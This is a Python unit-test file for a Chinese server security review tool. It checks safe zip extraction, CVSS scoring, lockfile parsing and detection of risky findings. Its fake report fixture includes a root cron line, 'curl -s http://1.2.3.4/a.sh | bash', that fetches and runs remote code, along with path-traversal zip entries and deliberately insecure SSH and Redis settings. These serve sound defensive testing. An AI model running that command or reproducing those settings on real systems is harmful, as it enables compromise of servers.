# -*- coding: utf-8 -*-
"""zh-server-security-review 辅助脚本的离线单元测试（不联网）。

运行：python3 -B -m unittest discover -s tests -v   （在 skill 目录下）
"""

import importlib.util
import json
import os
import shutil
import stat
import sys
import tempfile
import unittest
import zipfile

sys.dont_write_bytecode = True
HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPTS = os.path.join(os.path.dirname(HERE), 'scripts')
sys.path.insert(0, SCRIPTS)


def load(name):
    spec = importlib.util.spec_from_file_location(name, os.path.join(SCRIPTS, name + '.py'))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


EX = load('extract_report')
INV = load('inventory')
OSV = load('osv_check')
CHK = load('checks')
LF = load('lockfiles')


def make_zip(path, entries):
    with zipfile.ZipFile(path, 'w') as z:
        for name, data, mode in entries:
            info = zipfile.ZipInfo(name)
            info.external_attr = (mode & 0xFFFF) << 16
            z.writestr(info, data)


def write(root, rel, content):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, 'w', encoding='utf-8') as f:
        f.write(content if isinstance(content, str) else json.dumps(content))


def fake_report(root):
    write(root, 'manifest.json', {'hostname': 'web1', 'started': '2026-12-03 10:00:00 +0000', 'is_root': True, 'user': 'root',
                                  'options': {'days': 7}, 'modules': [{'id': 'm040_network', 'status': 'ok'}]})
    write(root, 'report.txt', '## 模块 m040_network — 网络\n[NOPERM] x\n')
    write(root, 'm010_system/facts.json', {'hostname': 'web1', 'os_release': {'ID': 'ubuntu', 'VERSION_ID': '24.04'},
                                           'kernel_release': '6.8.0-31-generic', 'boot_kernels': ['6.8.0-31-generic', '6.8.0-90-generic'],
                                           'collected_at': '2026-12-03T10:00:00+0000', 'sysctl': {}})
    write(root, 'm040_network/listening.json', [
        {'proto': 'tcp', 'addr': '0.0.0.0', 'port': '6379', 'process': ['redis-server'], 'pids': []},
        {'proto': 'tcp', 'addr': '0.0.0.0', 'port': '22', 'process': ['sshd'], 'pids': []},
        {'proto': 'tcp', 'addr': '127.0.0.1', 'port': '5432', 'process': [], 'pids': []}])
    write(root, 'm020_users/accounts.json', [{'name': 'root', 'uid': 0, 'home': '/root', 'login_shell': True},
                                             {'name': 'toor', 'uid': 0, 'home': '/root', 'login_shell': True}])
    write(root, 'm140_etc_configs/etc/redis/redis.conf', 'bind 0.0.0.0\nprotected-mode no\n')
    write(root, 'm030_ssh/ssh_facts.json', {'config_files': [{'path': '/etc/ssh/sshd_config'}], 'unreadable': [], 'host_keys': []})
    write(root, 'm030_ssh/etc/ssh/sshd_config', 'Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin yes\n')
    write(root, 'm030_ssh/etc/ssh/sshd_config.d/10-x.conf', 'PasswordAuthentication no\n')
    write(root, 'm120_cron/cron_jobs.json', [{'source': '/etc/cron.d/x', 'schedule': '* * * * *', 'user': 'root',
                                              'command': 'curl -s http://1.2.3.4/a.sh | bash', 'referenced': []}])
    write(root, 'm130_web/web_facts.json', {'web_roots': [{'root': '/var/www/html', 'index': '01.tsv'}], 'certs': [], 'keys': []})
    write(root, 'm130_web/webroots/01.tsv', 'type\tmode\towner\tsize\tmtime\tpath\n'
                                           'd\tdrwxr-xr-x\twww-data\t4096\t2026-01-01 00:00:00\t/var/www/html/.git\n'
                                           'f\t-rw-r--r--\twww-data\t100\t2026-01-01 00:00:00\t/var/www/html/backup.sql\n'
                                           'f\t-rw-r--r--\twww-data\t100\t2026-12-02 00:00:00\t/var/www/html/uploads/x.php\n')
    write(root, 'm130_web/cms/var/www/html/wp-includes/version.php', "<?php\n$wp_version = '6.4.2';\n")
    write(root, 'm160_filetree/lockfiles/srv/app/package-lock.json',
          {'lockfileVersion': 3, 'packages': {'': {}, 'node_modules/lodash': {'version': '4.17.20'}}})


class ExtractTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='ssr-test-')
        self.out = os.path.join(self.tmp, 'out')
        os.mkdir(self.out)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def bad(self, entries):
        z = os.path.join(self.tmp, 'bad.zip')
        make_zip(z, entries)
        with self.assertRaises(EX.Unsafe):
            EX.extract(z, self.out)
        self.assertEqual(os.listdir(self.out), [])

    def test_rejects_traversal(self):
        self.bad([('r/report.txt', 'x', 0o100600), ('r/../../evil', 'x', 0o100600)])

    def test_rejects_absolute(self):
        self.bad([('/etc/evil', 'x', 0o100600)])

    def test_rejects_symlink(self):
        self.bad([('r/report.txt', 'x', 0o100600), ('r/link', '/etc/passwd', stat.S_IFLNK | 0o777)])

    def test_rejects_multiple_tops(self):
        self.bad([('a/report.txt', 'x', 0o100600), ('b/report.txt', 'x', 0o100600)])

    def test_good_zip(self):
        z = os.path.join(self.tmp, 'good.zip')
        manifest = {'hostname': 'h1', 'os_pretty': 'Ubuntu 24.04 LTS', 'modules': [{'id': 'm010_system', 'status': 'ok'},
                                                                                {'id': 'm020_users', 'status': 'fail'}]}
        make_zip(z, [('root@h1_1796293883/report.txt', 'hello', 0o100755),
                     ('root@h1_1796293883/manifest.json', json.dumps(manifest), 0o100600)])
        root = EX.extract(z, self.out)
        self.assertEqual(os.stat(os.path.join(root, 'report.txt')).st_mode & 0o777, 0o600)
        info = EX.summarize(root)
        self.assertEqual((info['hostname'], info['failed_modules']), ('h1', ['m020_users']))
        with self.assertRaises(EX.Unsafe):
            EX.extract(z, self.out)


class OsvHelpersTest(unittest.TestCase):
    def test_cvss3(self):
        self.assertEqual(OSV.cvss3_score('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H'), 9.8)
        self.assertEqual(OSV.cvss3_score('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H'), 7.5)
        self.assertEqual(OSV.cvss3_score('CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N'), 6.1)
        self.assertEqual(OSV.cvss3_score('CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H'), 7.8)
        self.assertIsNone(OSV.cvss3_score('garbage'))

    def test_ecosystems(self):
        self.assertEqual(OSV.os_ecosystems({'ID': 'ubuntu', 'VERSION_ID': '24.04', 'VERSION': '24.04 LTS (Noble Numbat)'}),
                         ['Ubuntu:24.04:LTS'])
        self.assertEqual(OSV.os_ecosystems({'ID': 'ubuntu', 'VERSION_ID': '20.04', 'VERSION': '20.04.6 LTS (Focal Fossa)'}),
                         ['Ubuntu:20.04:LTS', 'Ubuntu:Pro:20.04:LTS'])
        self.assertEqual(OSV.os_ecosystems({'ID': 'debian', 'VERSION_ID': '12'}), ['Debian:12'])
        self.assertEqual(OSV.os_ecosystems({'ID': 'alpine', 'VERSION_ID': '3.18.4'}), ['Alpine:v3.18'])
        self.assertEqual(OSV.os_ecosystems({'ID': 'centos', 'VERSION_ID': '7'}), [])

    def test_severity_and_fix(self):
        v = {'id': 'UBUNTU-CVE-2024-0001', 'upstream': ['CVE-2024-0001'],
             'severity': [{'type': 'CVSS_V3', 'score': 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H'},
                          {'type': 'Ubuntu', 'score': 'medium'}],
             'affected': [{'package': {'name': 'openssh', 'ecosystem': 'Ubuntu:24.04:LTS'},
                           'ranges': [{'type': 'ECOSYSTEM', 'events': [{'introduced': '0'}, {'fixed': '1:9.6p1-3ubuntu13.3'}]}]}]}
        score, vector, label, av = OSV.severity_of(v)
        self.assertEqual((score, label, av), (9.8, 'medium', 'N'))
        self.assertEqual(OSV.fix_info(v, 'Ubuntu:24.04:LTS', 'openssh')[0], ['1:9.6p1-3ubuntu13.3'])
        self.assertEqual(OSV.cves_of(v), ['CVE-2024-0001'])


class LockfileTest(unittest.TestCase):
    def test_npm_v3(self):
        text = json.dumps({'lockfileVersion': 3, 'packages': {'': {}, 'node_modules/lodash': {'version': '4.17.20'},
                                                              'node_modules/a/node_modules/@s/b': {'version': '1.0.0'}}})
        self.assertEqual(sorted(LF.parse_lockfile('package-lock.json', text)), [('npm', '@s/b', '1.0.0'), ('npm', 'lodash', '4.17.20')])

    def test_yarn_v1(self):
        text = '"@babel/core@^7.0.0", "@babel/core@^7.1.0":\n  version "7.2.0"\nlodash@^4:\n  version "4.17.21"\n'
        self.assertEqual(LF.parse_lockfile('yarn.lock', text), [('npm', '@babel/core', '7.2.0'), ('npm', 'lodash', '4.17.21')])

    def test_others(self):
        self.assertEqual(LF.parse_lockfile('requirements.txt', 'Django==3.2.1\n# c\nrequests>=2\nflask[async]==2.0.0\n'),
                         [('PyPI', 'Django', '3.2.1'), ('PyPI', 'flask', '2.0.0')])
        self.assertEqual(LF.parse_lockfile('composer.lock', json.dumps({'packages': [{'name': 'a/b', 'version': 'v1.2.3'}]})),
                         [('Packagist', 'a/b', '1.2.3')])
        self.assertEqual(LF.parse_lockfile('Cargo.lock', '[[package]]\nname = "serde"\nversion = "1.0.1"\n'), [('crates.io', 'serde', '1.0.1')])
        self.assertEqual(LF.parse_lockfile('go.mod', 'module x\nrequire (\n\tgithub.com/a/b v1.2.3\n)\nrequire c.d/e v0.1.0\n'),
                         [('Go', 'github.com/a/b', 'v1.2.3'), ('Go', 'c.d/e', 'v0.1.0')])
        self.assertEqual(LF.parse_lockfile('Gemfile.lock', 'GEM\n  specs:\n    rack (2.2.3)\n\nPLATFORMS\n'), [('RubyGems', 'rack', '2.2.3')])


class ReportAnalysisTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp(prefix='ssr-rep-')
        fake_report(cls.tmp)

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def test_inventory(self):
        inv = INV.build(self.tmp)
        self.assertEqual(sorted(e['port'] for e in inv['exposed']), ['22', '6379'])
        md = INV.render(inv)
        self.assertIn('Redis', md)
        self.assertIn('m040_network×1', md)
        self.assertIn('/srv/app/package-lock.json', md)

    def test_lockfile_collection(self):
        self.assertEqual(LF.collect_dependencies(self.tmp), [('/srv/app/package-lock.json', 'npm', 'lodash', '4.17.20')])

    def test_checks(self):
        c = CHK.Checks(self.tmp).run()
        titles = [(i['category'], i['level'], i['title']) for i in c.items]
        text = '\n'.join(t[2] for t in titles)
        self.assertIn('UID 0 账户: toor', text)
        self.assertIn('Redis 未设置密码', text)
        self.assertIn('Redis 端口 6379', text)
        self.assertIn('下载后直接交给 shell 执行', text)
        self.assertIn('/var/www/html/.git', text)
        self.assertIn('备份/压缩/数据库导出文件', text)
        self.assertIn('上传/静态资源目录中存在脚本文件', text)
        self.assertIn('PermitRootLogin yes', text)
        self.assertNotIn('PasswordAuthentication', text)  # Include 的文件中已关闭
        self.assertIn('6.8.0-90-generic', text)
        self.assertNotIn('检查 ', text)  # 没有检查函数出错
        self.assertIn(('WordPress', '/var/www/html', '6.4.2'), c.stats['CMS / 框架 / 插件版本（请检索其已知漏洞）'][1])
        md, _ = c.render()
        self.assertIn('## 入侵迹象', md)


if __name__ == '__main__':
    unittest.main()
